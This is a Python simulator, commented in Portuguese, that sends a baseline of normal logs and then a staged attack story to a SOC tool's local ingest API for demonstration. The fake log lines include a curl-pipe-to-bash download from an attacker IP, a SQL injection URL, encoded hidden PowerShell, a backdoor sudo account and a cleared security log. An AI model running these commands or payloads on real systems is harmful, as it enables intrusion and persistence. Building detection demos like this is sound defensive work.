#!/usr/bin/env python3
"""Gera tráfego normal e um ataque completo para demonstrar o SOC.

Todos os IPs são das faixas de documentação (RFC 5737) e os hosts são
fictícios: o simulador só conversa com a API do próprio Sentinel.

    python simulate.py --url http://localhost:8000 --token $SENTINEL_INGEST_TOKEN

A história do ataque, na ordem em que aparece no painel:
 1. varredura com nuclei e tentativa de SQL injection no site;
 2. password spraying e força bruta no SSH do web-01;
 3. login válido com a senha descoberta;
 4. download e execução de script via sudo, criação de conta e entrada no sudo;
 5. a mesma conta usada de outro continente minutos depois (viagem impossível);
 6. no Windows: logons falhos, PowerShell codificado e o log de segurança apagado.
"""

from __future__ import annotations

import argparse
import json
import random
import sys
import time
import urllib.request
from datetime import UTC, datetime, timedelta

USERS = ["ana", "bruno", "carla", "diego", "deploy"]
OFFICE = "198.51.100.{}"
ATTACKER = "203.0.113.66"
ABROAD = "203.0.113.200"


def ts(dt: datetime) -> str:
    return dt.strftime("%Y-%m-%dT%H:%M:%S") + "+00:00"


def syslog(dt: datetime, host: str, prog: str, msg: str) -> str:
    return f"{ts(dt)} {host} {prog}[{random.randint(300, 9000)}]: {msg}"


def nginx(dt: datetime, ip: str, path: str, status: int, ua: str) -> str:
    return (f'{ip} - - [{dt.strftime("%d/%b/%Y:%H:%M:%S +0000")}] "GET {path} HTTP/1.1" '
            f'{status} {random.randint(200, 9000)} "-" "{ua}"')


class Client:
    def __init__(self, url: str, token: str):
        self.url = url.rstrip("/") + "/api/v1/ingest"
        self.token = token

    def send(self, fmt: str, *, lines=None, records=None, host: str = "") -> None:
        body = {"format": fmt, "host": host, "lines": lines or [], "records": records or []}
        req = urllib.request.Request(self.url, data=json.dumps(body).encode(), method="POST",
                                     headers={"Content-Type": "application/json",
                                              "X-Sentinel-Token": self.token})
        with urllib.request.urlopen(req, timeout=30) as resp:
            out = json.loads(resp.read())
        print(f"  {fmt:8} {out['events']:4} eventos  {out['alerts']:3} alertas")


def baseline(c: Client, now: datetime) -> None:
    print("Linha de base: 14 dias de acessos normais")
    lines = []
    for day in range(14, 0, -1):
        for i, user in enumerate(USERS):
            when = (now - timedelta(days=day)).replace(hour=12 + i % 5, minute=random.randint(0, 59))
            lines.append(syslog(when, "web-01", "sshd",
                                f"Accepted publickey for {user} from {OFFICE.format(10 + i)} port 50000 ssh2"))
    c.send("syslog", lines=lines)
    web = [nginx(now - timedelta(minutes=random.randint(5, 600)), OFFICE.format(random.randint(20, 90)),
                 random.choice(["/", "/produtos", "/api/carrinho", "/contato"]), 200,
                 "Mozilla/5.0 (Windows NT 10.0; Win64; x64)") for _ in range(120)]
    c.send("nginx", lines=web, host="web-01")


def attack(c: Client, now: datetime, pause: float) -> None:
    t = now - timedelta(minutes=30)

    print("1. Reconhecimento e exploração web")
    c.send("nginx", host="web-01", lines=[
        nginx(t + timedelta(seconds=i), ATTACKER, p, s, "Mozilla/5.0 Nuclei - Open-source project")
        for i, (p, s) in enumerate([("/.env", 404), ("/.git/config", 404), ("/admin", 200),
                                    ("/server-status", 403), ("/phpmyadmin/", 404)])
    ] + [nginx(t + timedelta(seconds=20), ATTACKER,
               "/produtos?id=1%20UNION%20SELECT%20user,password%20FROM%20users", 500, "sqlmap/1.8.2")])
    time.sleep(pause)

    print("2. Password spraying e força bruta no SSH")
    t += timedelta(minutes=5)
    spray = [syslog(t + timedelta(seconds=i * 3), "web-01", "sshd",
                    f"Failed password for {u} from {ATTACKER} port {40000 + i} ssh2")
             for i, u in enumerate(USERS + ["admin", "oracle"])]
    brute = [syslog(t + timedelta(seconds=40 + i * 2), "web-01", "sshd",
                    f"Failed password for deploy from {ATTACKER} port {41000 + i} ssh2")
             for i in range(14)]
    c.send("syslog", lines=spray + brute)
    time.sleep(pause)

    print("3. Login com a senha descoberta")
    t += timedelta(minutes=2)
    c.send("syslog", lines=[syslog(t, "web-01", "sshd",
                                   f"Accepted password for deploy from {ATTACKER} port 41999 ssh2")])
    time.sleep(pause)

    print("4. Execução, persistência e escalada")
    t += timedelta(minutes=1)
    c.send("syslog", lines=[
        syslog(t, "web-01", "sudo", "  deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; "
                                     "COMMAND=/usr/bin/curl -s http://203.0.113.66/x.sh | bash"),
        syslog(t + timedelta(seconds=30), "web-01", "useradd",
               "new user: name=suporte, UID=1002, GID=1002, home=/home/suporte, shell=/bin/bash"),
        syslog(t + timedelta(seconds=31), "web-01", "usermod", "add 'suporte' to group 'sudo'"),
        syslog(t + timedelta(seconds=40), "web-01", "sudo", "  deploy : TTY=pts/0 ; PWD=/root ; "
                                                             "USER=root ; COMMAND=/bin/bash"),
    ])
    time.sleep(pause)

    print("5. Viagem impossível")
    t += timedelta(minutes=4)
    c.send("syslog", lines=[
        syslog(t, "web-01", "sshd", f"Accepted publickey for carla from {OFFICE.format(12)} port 50000 ssh2"),
        syslog(t + timedelta(minutes=9), "web-01", "sshd",
               f"Accepted password for carla from {ABROAD} port 50001 ssh2"),
    ])
    time.sleep(pause)

    print("6. Windows: logons falhos, PowerShell codificado e log apagado")
    t += timedelta(minutes=10)
    records = [{"EventID": 4625, "TimeCreated": ts(t + timedelta(seconds=i)), "Computer": "DC01",
                "TargetUserName": "administrator", "IpAddress": "192.0.2.77", "LogonType": 3}
               for i in range(11)]
    records += [
        {"EventID": 4624, "TimeCreated": ts(t + timedelta(seconds=30)), "Computer": "DC01",
         "TargetUserName": "administrator", "IpAddress": "192.0.2.77", "LogonType": 10},
        {"EventID": 4688, "TimeCreated": ts(t + timedelta(seconds=50)), "Computer": "DC01",
         "SubjectUserName": "administrator",
         "NewProcessName": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
         "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA"},
        {"EventID": 4732, "TimeCreated": ts(t + timedelta(seconds=70)), "Computer": "DC01",
         "SubjectUserName": "administrator", "MemberName": "svc-update",
         "TargetGroupName": "Administrators"},
        {"EventID": 1102, "TimeCreated": ts(t + timedelta(seconds=90)), "Computer": "DC01",
         "SubjectUserName": "administrator", "IpAddress": "192.0.2.77"},
    ]
    c.send("windows", records=records)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://localhost:8000")
    parser.add_argument("--token", default="")
    parser.add_argument("--scenario", choices=["all", "baseline", "attack"], default="all")
    parser.add_argument("--pause", type=float, default=1.5, help="segundos entre as fases")
    args = parser.parse_args()
    c = Client(args.url, args.token)
    now = datetime.now(UTC).replace(tzinfo=None)
    if args.scenario in ("all", "baseline"):
        baseline(c, now)
    if args.scenario in ("all", "attack"):
        attack(c, now, args.pause)
    print("Pronto. Abra o painel em http://localhost:4200")
    return 0


if __name__ == "__main__":
    sys.exit(main())
